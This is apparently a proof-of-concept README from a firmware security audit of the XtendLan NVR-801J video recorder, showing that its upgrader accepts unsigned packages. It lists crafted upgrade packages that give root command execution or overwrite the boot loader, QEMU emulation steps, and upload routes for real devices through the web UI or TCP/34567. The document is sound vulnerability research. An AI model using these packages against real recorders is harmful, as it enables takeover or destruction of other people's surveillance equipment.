# B16-11 PoC — XtendLan NVR-801J, unsigned firmware upgrade package

Target: `/var/Sofia` from `FW-NVR-801J__V4.02.R11.20150429.zip`
(sha256 `d08403656d0b00a18c294d2bc4ffa90507e4b498f15588c2da9e7d9c8516ac56`, Xiongmai `CUpgrader`).

## What the PoC proves

An upgrade package is a plain zip holding a clear-text `InstallDesc` (JSON) plus image files.
The upgrader never authenticates it: no signature, MAC or checksum is verified, the uImage
CRC fields are ignored, and the flash destination `[ih_load, ih_load+ih_size)` is taken from the
(attacker-supplied) uImage header. `InstallDesc` also offers a `"Shell"` command whose `"Script"`
string is passed to `system()` as root.

## Build the packages

```sh
~/.conda/envs/iotverify/bin/python -I poc/mkpoc.py /tmp/poc
```

| package | InstallDesc | demonstrates |
|---|---|---|
| `poc_shell.zip` | `{"Command":"Shell","Script":"<cmd>"}` | root command execution |
| `poc_burn_uboot.zip` | `Burn boot-poc.img` (load=0x10000, size=0x1000) | erase/write inside the boot/u-boot partition |
| `poc_burnall_zero.zip` | `BurnAll boot0-poc.img` (load=0, size=0x7F000) | `BurnAll` has no size check; offset 0 accepted |
| `poc_badcrc.zip` | `Burn boot-poc.img` with ih_hcrc/ih_dcrc = deadbeef | uImage CRCs are never checked |
| `poc_skipcheck.zip` | Hardware/Vendor/Version = `"SkipCheck"` | compatibility checks disabled by the package itself |
| `poc_wronghw.zip` | Hardware = `BOGUS-BOARD` | negative control: refused |

## Run in full-system QEMU (unmodified vendor rootfs and binary)

```sh
export PATH=$HOME/.conda/envs/iotverify/bin:$HOME/.local/go/bin:$PATH
bash poc/emu/run_vm.sh ~/FirmwareUpdateAudit/downloads/batch_16/xtendlan/FW-NVR-801J__V4.02.R11.20150429.zip /tmp/b16-11
# serial console of the run: /tmp/b16-11/vm/console.log   (reference transcript: poc/emu/console.log)
```

`run_vm.sh` unpacks the firmware (`poc/unpack.py`), builds the packages, assembles the vendor
rootfs exactly as `/etc/init.d/rcS` mounts it (romfs → `/`, user → `/usr`, web → `/mnt/web`,
custom → `/mnt/custom`, logo → `/mnt/logo`) into an initramfs with a lab `/init`, and boots
`qemu-system-arm -M virt` (Debian `vmlinuz-6.1.0-50-armmp`, one CPU, TCG, no network). The lab
init runs `/var/Sofia --upgrade "<package>"` for each package and prints markers
`LAB_TEST_BEGIN <name>` … `LAB_TEST_END <name> rc=<n>`.

Lab stand-ins (the binary is not modified): `/proc/mtd` is a regular file with the board's real
partition layout (`mtdparts=hi_sfc:512K(boot),4M(romfs),5632K(usr),1536K(web),3M(custom),256K(logo),1280K(mtd)`,
a string inside `Sofia` at 0x8ec127) and `/dev/mtd0..6` are sparse regular files, because the
generic kernel has no SPI-NOR driver. `open/read/lseek` work, the `MEMERASE` ioctl does not, so
the run stops at `Mem Erase Failed` — everything the upgrader decides before the first erase
is real output of the unmodified binary.

Note on the CLI: `Sofia --upgrade` removes the first and the last character of `argv[2]`
(0x282c78–0x282cb4), hence the file name is passed in literal double quotes. The CLI is not a
separate code path: it streams the file in 32 KiB chunks to `CUpgrader::putBuffer()` and then
triggers the same `onUpgrade`/`upgrade` routine as the DVRIP/HTTP upload.

## Static cross-checks

```sh
~/.conda/envs/iotverify/bin/python -I poc/dis.py <Sofia> va 0x683848 420      # CUpgrader::burnPartion
~/.conda/envs/iotverify/bin/python -I poc/dis.py <Sofia> va 0x6855d8 15       # "Shell" -> system()
~/.conda/envs/iotverify/bin/python -I poc/dis.py <Sofia> xref 0x92fcca        # "BurnPartion '%s' to [%08x, %08x]"
```

## On a real device (not performed — no hardware was used)

Upload any package above through the firmware-upgrade page of the web UI or the DVRIP
`OPSystemUpgrade` request (TCP/34567), or, with a shell on the device,
`/var/Sofia --upgrade '"/mnt/usb/poc_shell.zip"'`. Do not flash `Burn*` packages to hardware you
need: they overwrite the boot loader.
